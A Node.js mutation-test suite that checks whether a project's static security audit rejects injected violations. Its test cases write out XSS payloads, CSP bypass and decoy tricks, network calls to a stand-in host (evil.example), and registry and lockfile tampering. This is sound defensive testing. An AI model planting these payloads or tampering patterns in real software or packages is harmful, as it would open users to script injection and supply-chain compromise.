// Mutation tests for tools/security-audit.mjs: a static gate that never fails is worthless.
// Copy the repo (sources + built artefacts) into a temp dir, inject one violation, and require a non-zero exit.
import assert from 'node:assert/strict';
import { cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { ROOT } from './w5-helpers.mjs';

const COPY = ['tools', 'packages', 'apps', 'assets', 'docs', '.build', 'dist', 'index.html', 'widget.html', '.nojekyll', 'README.md', 'SECURITY.md', 'CONTRIBUTING.md', 'THIRD_PARTY_NOTICES.md', 'package.json', 'package-lock.json', 'tsconfig.json'];

function makeCopy() {
  const dir = mkdtempSync(join(tmpdir(), 'ghostip-audit-'));
  for (const name of COPY) {
    const from = join(ROOT, name);
    if (existsSync(from)) cpSync(from, join(dir, name), { recursive: true });
  }
  symlinkSync(join(ROOT, 'node_modules'), join(dir, 'node_modules'), 'dir');
  return dir;
}

function runAudit(dir) {
  const r = spawnSync(process.execPath, ['tools/security-audit.mjs'], { cwd: dir, encoding: 'utf8', timeout: 60_000 });
  return { status: r.status, out: `${r.stdout}\n${r.stderr}` };
}

function edit(dir, rel, fn) {
  const p = join(dir, rel);
  const before = readFileSync(p, 'utf8');
  const after = fn(before);
  assert.notEqual(after, before, `mutation must change ${rel}`);
  writeFileSync(p, after);
}

function append(dir, rel, text) {
  edit(dir, rel, (s) => `${s}\n${text}\n`);
}

function bothHtml(dir, fn) {
  edit(dir, 'index.html', fn);
  edit(dir, 'dist/index.html', fn);
}

function mutateJson(dir, rel, fn) {
  const p = join(dir, rel);
  const obj = JSON.parse(readFileSync(p, 'utf8'));
  fn(obj);
  writeFileSync(p, `${JSON.stringify(obj, null, 2)}\n`);
}


const META_RE = /<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]*)">/;
const csp = (s) => META_RE.exec(s)[1];
const LAX = "default-src * 'unsafe-inline' 'unsafe-eval'";
/** Replace the real CSP meta in both the source and the built copy of both pages. */
function replaceMeta(d, fn) {
  for (const f of ['index.html', 'widget.html', 'dist/index.html', 'dist/widget.html']) {
    edit(d, f, (s) => s.replace(META_RE, (m, c) => fn(m, c)));
  }
}
/** Insert markup before </body> in the source and the built copy of index.html. */
function injectBody(d, markup) {
  bothHtml(d, (s) => s.replace('</body>', `${markup}</body>`));
}
/** Recompute dist/SHA256SUMS exactly like tools/build.mjs so that ONLY the content rule under test can fail. */
function resealDist(d) {
  const files = [];
  (function walk(dir) {
    for (const name of readdirSync(dir).sort()) {
      const p = join(dir, name);
      if (statSync(p).isDirectory()) walk(p);
      else if (name !== 'SHA256SUMS') files.push(p);
    }
  })(join(d, 'dist'));
  files.sort();
  const lines = files.map((f) => `${createHash('sha256').update(readFileSync(f)).digest('hex')}  ${f.slice(join(d, 'dist').length + 1)}`);
  writeFileSync(join(d, 'dist', 'SHA256SUMS'), `${lines.join('\n')}\n`);
}

const MUTATIONS = [
  ['innerHTML += in a TS source', (d) => append(d, 'packages/ui/vault.ts', 'declare const el: HTMLElement; el.innerHTML += "x";'), /innerHTML/i],
  ['bracket-notation innerHTML', (d) => append(d, 'packages/ui/vault.ts', 'declare const el: HTMLElement; el["innerHTML"] = "x";'), /innerHTML/i],
  ['insertAdjacentHTML', (d) => append(d, 'packages/ui/vault.ts', 'declare const el: HTMLElement; el.insertAdjacentHTML("beforeend", "x");'), /insertAdjacentHTML/],
  ['document.write', (d) => append(d, 'packages/ui/vault.ts', 'document.write("x");'), /document\.write/],
  ['eval', (d) => append(d, 'packages/ui/vault.ts', 'eval("1");'), /eval/],
  ['Math.random', (d) => append(d, 'packages/ui/vault.ts', 'export const w5r = Math.random();'), /Math\.random/],
  ['string setTimeout', (d) => append(d, 'packages/ui/vault.ts', 'setTimeout("alert(1)", 1);'), /setTimeout/],
  ['fetch( in a TS source (not only in bundles)', (d) => append(d, 'packages/ui/vault.ts', 'export const w5f = () => fetch("https://evil.example/");'), /fetch|network/i],
  ['new WebSocket in a TS source', (d) => append(d, 'packages/ui/vault.ts', 'export const w5w = () => new WebSocket("wss://evil.example/");'), /WebSocket|network/i],
  ['navigator.sendBeacon in a TS source', (d) => append(d, 'packages/ui/vault.ts', 'export const w5b = () => navigator.sendBeacon("https://evil.example/");'), /sendBeacon|network/i],
  ['unsafe-inline added to script-src', (d) => bothHtml(d, (s) => s.replace("script-src 'self'", "script-src 'self' 'unsafe-inline'")), /CSP/],
  ['connect-src opened to https:', (d) => bothHtml(d, (s) => s.replace("connect-src 'none'", 'connect-src https:')), /CSP/],
  ['report-uri added to CSP', (d) => bothHtml(d, (s) => s.replace("connect-src 'none'", "connect-src 'none'; report-uri https://evil.example/r")), /CSP|report/i],
  ['second CSP meta (duplicate)', (d) => bothHtml(d, (s) => s.replace('</head>', `<meta http-equiv="Content-Security-Policy" content="default-src *"></head>`)), /CSP/],
  ['inline <script>', (d) => bothHtml(d, (s) => s.replace('</body>', '<script>alert(1)</script></body>')), /script/i],
  ['inline on* handler', (d) => bothHtml(d, (s) => s.replace('<main', '<main onclick="x()"')), /handler|on[a-z]+/i],
  ['unsandboxed iframe', (d) => bothHtml(d, (s) => s.replace('</body>', '<iframe src="x.html"></iframe></body>')), /iframe/i],
  ['iframe sandbox allow-scripts+allow-same-origin', (d) => bothHtml(d, (s) => s.replace('</body>', '<iframe sandbox="allow-scripts allow-same-origin" src="x.html"></iframe></body>')), /iframe/i],
  ['meta refresh', (d) => bothHtml(d, (s) => s.replace('</head>', '<meta http-equiv="refresh" content="0;url=https://evil.example/"></head>')), /refresh/i],
  ['external link to non-allowlisted host', (d) => bothHtml(d, (s) => s.replace('</body>', '<a href="https://evil.example/" rel="noopener noreferrer">x</a></body>')), /External link|allowlisted/i],
  ['external allowlisted link without noreferrer', (d) => bothHtml(d, (s) => s.replace('</body>', '<a href="https://github.com/x">x</a></body>')), /noreferrer|noopener/i],
  ['data: URL in <a href>', (d) => bothHtml(d, (s) => s.replace('</body>', '<a href="data:text/html,x">x</a></body>')), /scheme/i],
  ['javascript: URL', (d) => bothHtml(d, (s) => s.replace('</body>', '<a href="javascript:alert(1)">x</a></body>')), /javascript/i],
  ['remote script src', (d) => bothHtml(d, (s) => s.replace('</body>', '<script src="https://cdn.example/x.js"></script></body>')), /Remote|subresource/i],
  ['<base> element', (d) => bothHtml(d, (s) => s.replace('</head>', '<base href="https://evil.example/"></head>')), /base/i],
  ['remote @import in site.css', (d) => append(d, 'assets/site.css', '@import url("https://evil.example/x.css");'), /site\.css|remote/i],
  ['LICENSE.md added', (d) => writeFileSync(join(d, 'LICENSE.md'), 'MIT\n'), /License/i],
  ['licence (British) file in packages/', (d) => writeFileSync(join(d, 'packages', 'LICENCE.txt'), 'x\n'), /License/i],
  ['COPYING in dist/', (d) => writeFileSync(join(d, 'dist', 'COPYING'), 'x\n'), /License|file type/i],
  ['license field in package.json', (d) => mutateJson(d, 'package.json', (p) => { p.license = 'MIT'; }), /license/i],
  ['postinstall lifecycle script', (d) => mutateJson(d, 'package.json', (p) => { p.scripts.postinstall = 'node x.js'; }), /postinstall|lifecycle/i],
  ['npm overrides', (d) => mutateJson(d, 'package.json', (p) => { p.overrides = { uqr: '0.0.1' }; }), /overrides/i],
  ['.npmrc present', (d) => writeFileSync(join(d, '.npmrc'), 'registry=https://evil.example/\n'), /npmrc/i],
  ['extra runtime dependency', (d) => mutateJson(d, 'package.json', (p) => { p.dependencies.left = '1.0.0'; }), /dependencies/i],
  ['lockfile resolved from non-registry host', (d) => mutateJson(d, 'package-lock.json', (l) => { l.packages['node_modules/uqr'].resolved = 'https://evil.example/uqr-0.1.3.tgz'; }), /registry\.npmjs\.org|resolve/i],
  ['lockfile entry without integrity', (d) => mutateJson(d, 'package-lock.json', (l) => { delete l.packages['node_modules/uqr'].integrity; }), /integrity|sha512/i],
  ['unreviewed install script in lockfile', (d) => mutateJson(d, 'package-lock.json', (l) => { l.packages['node_modules/uqr'].hasInstallScript = true; }), /install script/i],
  ['copyleft license in lockfile', (d) => mutateJson(d, 'package-lock.json', (l) => { l.packages['node_modules/uqr'].license = 'GPL-3.0'; }), /license/i],
  ['SBOM component removed', (d) => mutateJson(d, 'dist/sbom.cdx.json', (s) => { s.components.pop(); }), /SBOM|lockfile/i],
  ['SBOM component hash tampered', (d) => mutateJson(d, 'dist/sbom.cdx.json', (s) => { s.components[0].hashes[0].content = 'sha512-AAAA'; }), /SBOM|lockfile/i],
  ['SBOM component licence emptied', (d) => mutateJson(d, 'dist/sbom.cdx.json', (s) => { s.components[0].licenses = []; }), /licen/i],
  // ---- V1: CSP meta decoys and tokenisation bypasses ----
  ['strict CSP only inside an HTML comment (no real CSP meta)', (d) => replaceMeta(d, (m) => `<!-- ${m} -->`), /CSP/],
  ['strict CSP only inside <noscript> (ignored by script-enabled browsers)', (d) => replaceMeta(d, (m) => `<noscript>${m}</noscript>`), /CSP|noscript|inert/i],
  ['strict CSP only inside <template>', (d) => replaceMeta(d, (m) => `<template>${m}</template>`), /CSP|template|inert/i],
  ['strict CSP only inside a <textarea> raw-text decoy', (d) => replaceMeta(d, (m) => `<textarea>${m}</textarea>`), /CSP/],
  ['strict CSP only inside a <title> raw-text decoy', (d) => replaceMeta(d, (m) => `<title>${m}</title>`), /CSP/],
  ['CSP downgraded to http-equiv=Content-Security-Policy-Report-Only', (d) => replaceMeta(d, (m) => m.replace('Content-Security-Policy', 'Content-Security-Policy-Report-Only')), /CSP|http-equiv/i],
  ['real CSP meta plus a strict Report-Only decoy and a lax real policy', (d) => replaceMeta(d, (m, c) => `<meta http-equiv="Content-Security-Policy-Report-Only" content="${c}"><meta http-equiv="Content-Security-Policy" content="${LAX}">`), /CSP/],
  ['data-content decoy carries the strict policy, real content is lax', (d) => replaceMeta(d, (m, c) => `<meta http-equiv="Content-Security-Policy" data-content="${c}" content="${LAX}">`), /CSP/],
  ['lax CSP in a single-quoted content attribute with a strict data-content before it', (d) => replaceMeta(d, (m, c) => `<meta http-equiv='Content-Security-Policy' data-content="${c}" content='${LAX}'>`), /CSP/],
  ['lax CSP in an unquoted-attribute meta', (d) => replaceMeta(d, () => '<meta http-equiv=Content-Security-Policy content=default-src>'), /CSP/],
  ["entity-encoded 'unsafe-inline' in script-src", (d) => replaceMeta(d, (m, c) => `<meta http-equiv="Content-Security-Policy" content="${c.replace("script-src 'self'", 'script-src &apos;self&apos; &#39;unsafe-inline&#39;')}">`), /CSP/],
  ['duplicate content attribute (first strict, second lax)', (d) => replaceMeta(d, (m, c) => `<meta http-equiv="Content-Security-Policy" content="${c}" content="${LAX}">`), /CSP|duplicate/i],
  ['meta not exactly Content-Security-Policy (x- prefix) is a decoy', (d) => replaceMeta(d, (m, c) => `<meta http-equiv="X-Content-Security-Policy" content="${c}">`), /CSP|http-equiv/i],
  ['CSP meta moved after a resource-loading element', (d) => bothHtml(d, (s) => s.replace(META_RE, (m) => `<link rel="stylesheet" href="assets/site.css">${m}`)), /precede/i],
  // ---- V2: attribute-syntax bypasses (single-quoted, unquoted, spaces, slash separators, entities, case) ----
  ["external <a href='...'> with single quotes", (d) => injectBody(d, "<a href='https://evil.example/' rel='noopener noreferrer'>x</a>"), /External link|allowlisted/i],
  ['external <a href=...> unquoted', (d) => injectBody(d, '<a href=https://evil.example/ rel="noopener noreferrer">x</a>'), /External link|allowlisted/i],
  ['external <a href> with a leading space in the value', (d) => injectBody(d, '<a href=" https://evil.example/" rel="noopener noreferrer">x</a>'), /External link|allowlisted/i],
  ['external <a HREF> upper-case attribute name and protocol-relative URL', (d) => injectBody(d, '<A HREF=//evil.example/ REL="noopener noreferrer">x</A>'), /External link|allowlisted/i],
  ['allowlisted <a href> with rel in single quotes lacking noreferrer', (d) => injectBody(d, "<a href='https://github.com/x' rel='noopener'>x</a>"), /noreferrer|noopener/i],
  ['<a/onclick=...> slash-separated handler', (d) => injectBody(d, '<a/onclick=alert(1)>x</a>'), /handler|on[a-z]+/i],
  ['unquoted onload handler on <body>', (d) => bothHtml(d, (s) => s.replace('<body', '<body onload=x()')), /handler|on[a-z]+/i],
  ['handler with spaces around = and single quotes', (d) => injectBody(d, "<p onmouseover = 'x()'>x</p>"), /handler|on[a-z]+/i],
  ['<script/src=https://...> slash-separated remote script', (d) => injectBody(d, '<script/src=https://cdn.example/x.js></script>'), /Remote|subresource|URL|script/i],
  ['<script/> inline script via slash form', (d) => injectBody(d, '<script/>alert(1)</script>'), /script/i],
  ['<SCRIPT> upper-case inline script', (d) => injectBody(d, '<SCRIPT>alert(1)</SCRIPT>'), /script/i],
  ['<script src=local> carrying inline text as well', (d) => injectBody(d, '<script src=assets/ghostip-app.js>alert(1)</script>'), /script/i],
  ['javascript: URL via numeric entity in href', (d) => injectBody(d, '<a href="&#x6A;avascript:alert(1)">x</a>'), /javascript/i],
  ['javascript: URL via &Tab; entity inside the scheme', (d) => injectBody(d, '<a href="java&Tab;script:alert(1)">x</a>'), /javascript/i],
  ['javascript: URL with leading space and single quotes', (d) => injectBody(d, "<a href=' javascript:alert(1)'>x</a>"), /javascript/i],
  ['data: URL <a> with unquoted href', (d) => injectBody(d, '<a href=data:text/html;base64,AAAA>x</a>'), /scheme/i],
  ['unsandboxed iframe, upper-case and unquoted', (d) => injectBody(d, '<IFRAME SRC=x.html></IFRAME>'), /iframe/i],
  ["iframe sandbox allow-scripts+allow-same-origin in single quotes", (d) => injectBody(d, "<iframe sandbox='allow-scripts allow-same-origin' src=x.html></iframe>"), /iframe/i],
  ['remote iframe src protocol-relative unquoted', (d) => injectBody(d, '<iframe sandbox src=//evil.example/x></iframe>'), /iframe|Remote|URL/i],
  ['remote <img src> protocol-relative unquoted', (d) => injectBody(d, '<img src=//evil.example/x.png alt="">'), /Remote|URL|subresource/i],
  ["remote <img srcset> single quoted", (d) => injectBody(d, "<img srcset='https://evil.example/x.png 1x' alt=''>"), /Remote|URL|subresource/i],
  ['remote <link href> single quoted', (d) => injectBody(d, "<link rel='stylesheet' href='https://evil.example/x.css'>"), /Remote|URL|subresource/i],
  ['<form action> pointing at a remote origin', (d) => injectBody(d, '<form action=https://evil.example/ method=post></form>'), /Remote|URL|subresource/i],
  ['<button formaction=javascript:...>', (d) => injectBody(d, '<button formaction=javascript:alert(1)>x</button>'), /javascript/i],
  ['<a ping> beacon attribute', (d) => injectBody(d, '<a href="#x" ping="https://evil.example/p">x</a>'), /ping|Remote|URL/i],
  ['unquoted meta refresh', (d) => bothHtml(d, (s) => s.replace('</head>', '<meta http-equiv=refresh content="0;url=https://evil.example/"></head>')), /refresh/i],
  ['<STYLE> element in upper case', (d) => injectBody(d, '<STYLE>a{color:red}</STYLE>'), /style/i],
  ['inline STYLE attribute, unquoted and upper-case', (d) => injectBody(d, '<p STYLE=color:red>x</p>'), /style/i],
  ['<BASE/HREF=...> slash form', (d) => bothHtml(d, (s) => s.replace('</head>', '<BASE/HREF=https://evil.example/></head>')), /base|Forbidden/i],
  ['<OBJECT/DATA=...> slash form', (d) => injectBody(d, '<OBJECT/DATA=x.swf></OBJECT>'), /object|Forbidden/i],
  ['srcdoc attribute on an iframe', (d) => injectBody(d, "<iframe sandbox srcdoc='<script>alert(1)</script>'></iframe>"), /srcdoc/i],
  ['javascript: link hidden inside <noscript>', (d) => injectBody(d, '<noscript><a href="javascript:alert(1)">x</a></noscript>'), /javascript/i],
  ['unterminated comment swallowing the rest of the page', (d) => bothHtml(d, (s) => s.replace('</body>', '<!-- never closed </body>')), /comment|CSP|Unterminated/i],
  // ---- V3: dist/ is audited with the same rules and must match the sources and SHA256SUMS ----
  ['dist-only bundle tamper (benign bytes appended)', (d) => append(d, 'dist/assets/ghostip-widget.js', '//tampered'), /identical|differs|SHA256SUMS|mismatch/i],
  ['dist-only fetch( in the published app bundle', (d) => append(d, 'dist/assets/ghostip-app.js', 'fetch("https://evil.example/")'), /network|identical|differs/i],
  ['dist-only index.html differs from the source (valid markup)', (d) => edit(d, 'dist/index.html', (s) => s.replace('</body>', '<p>extra</p></body>')), /identical|differs/i],
  ['planted dist/evil.js not listed in SHA256SUMS', (d) => writeFileSync(join(d, 'dist', 'evil.js'), 'x\n'), /SHA256SUMS|unexpected/i],
  ['planted dist/evil.js listed in SHA256SUMS (no source counterpart)', (d) => { writeFileSync(join(d, 'dist', 'evil.js'), 'x\n'); resealDist(d); }, /unexpected|counterpart|source/i],
  ['planted dist/docs/evil.html with an inline script, correctly hashed', (d) => { writeFileSync(join(d, 'dist', 'docs', 'evil.html'), '<!doctype html><script>alert(1)</script>'); resealDist(d); }, /script|unexpected|counterpart/i],
  ['planted dist/docs/evil.js with innerHTML, correctly hashed', (d) => { writeFileSync(join(d, 'dist', 'docs', 'evil.js'), 'document.body.innerHTML = location.hash;\n'); resealDist(d); }, /Banned sink|unexpected|counterpart/i],
  ['planted dist/payload.wasm (unreviewed file type), correctly hashed', (d) => { writeFileSync(join(d, 'dist', 'payload.wasm'), '\0asm'); resealDist(d); }, /file type|unexpected|extension/i],
  ['symlink inside dist/', (d) => { symlinkSync('/etc/hostname', join(d, 'dist', 'docs', 'link.md')); resealDist(d); }, /symlink/i],
  ['SHA256SUMS lists a file that is not in dist/', (d) => append(d, 'dist/SHA256SUMS', `${'0'.repeat(64)}  docs/ghost.md`), /SHA256SUMS/i],
  ['SHA256SUMS digest does not match the file', (d) => edit(d, 'dist/SHA256SUMS', (s) => s.replace(/^[0-9a-f]/, (c) => (c === '0' ? '1' : '0'))), /SHA256SUMS|digest|hash/i],
  ['SHA256SUMS missing', (d) => rmSync(join(d, 'dist', 'SHA256SUMS')), /SHA256SUMS/i],
  ['app bundle over budget', (d) => append(d, 'assets/ghostip-app.js', `//${'x'.repeat(400 * 1024)}`), /budget|exceeds/i],
];

test('W5 AUDIT: clean copy of the repo passes all 7 gates (control)', () => {
  const dir = makeCopy();
  try {
    const r = runAudit(dir);
    assert.equal(r.status, 0, r.out);
    assert.match(r.out, /PASSED all 7/);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('W5 AUDIT: equivalent but differently spelled markup is still accepted (the tokenizer is tolerant, not over-strict)', () => {
  const dir = makeCopy();
  try {
    // single quotes, upper-case names, extra whitespace, entity-encoded apostrophes, harmless comment, external allowlisted link
    replaceMeta(dir, (m, c) => `<!-- note --><META  HTTP-EQUIV = 'content-security-policy'   CONTENT = '${c.replaceAll("'", '&#39;')}'  >`);
    injectBody(dir, "<a href='https://github.com/djshellshoxxx/GhosTip' REL='NOOPENER  noreferrer'>repo</a><noscript><p>no js</p></noscript>");
    resealDist(dir); // the page edits are applied to source and built copy alike; only the markup spelling is under test
    const r = runAudit(dir);
    assert.equal(r.status, 0, r.out);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

for (const [name, apply, expected] of MUTATIONS) {
  test(`W5 AUDIT mutation must FAIL the gate: ${name}`, () => {
    const dir = makeCopy();
    try {
      apply(dir);
      const r = runAudit(dir);
      assert.notEqual(r.status, 0, `audit unexpectedly passed:\n${r.out}`);
      if (process.env.W5_AUDIT_VERBOSE) console.log(`MUTANT ${name} => ${/Error: \[security-audit\] FAIL: (.*)/.exec(r.out)?.[1]}`);
      assert.match(r.out, expected, `audit failed for the wrong reason:\n${r.out}`);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
}
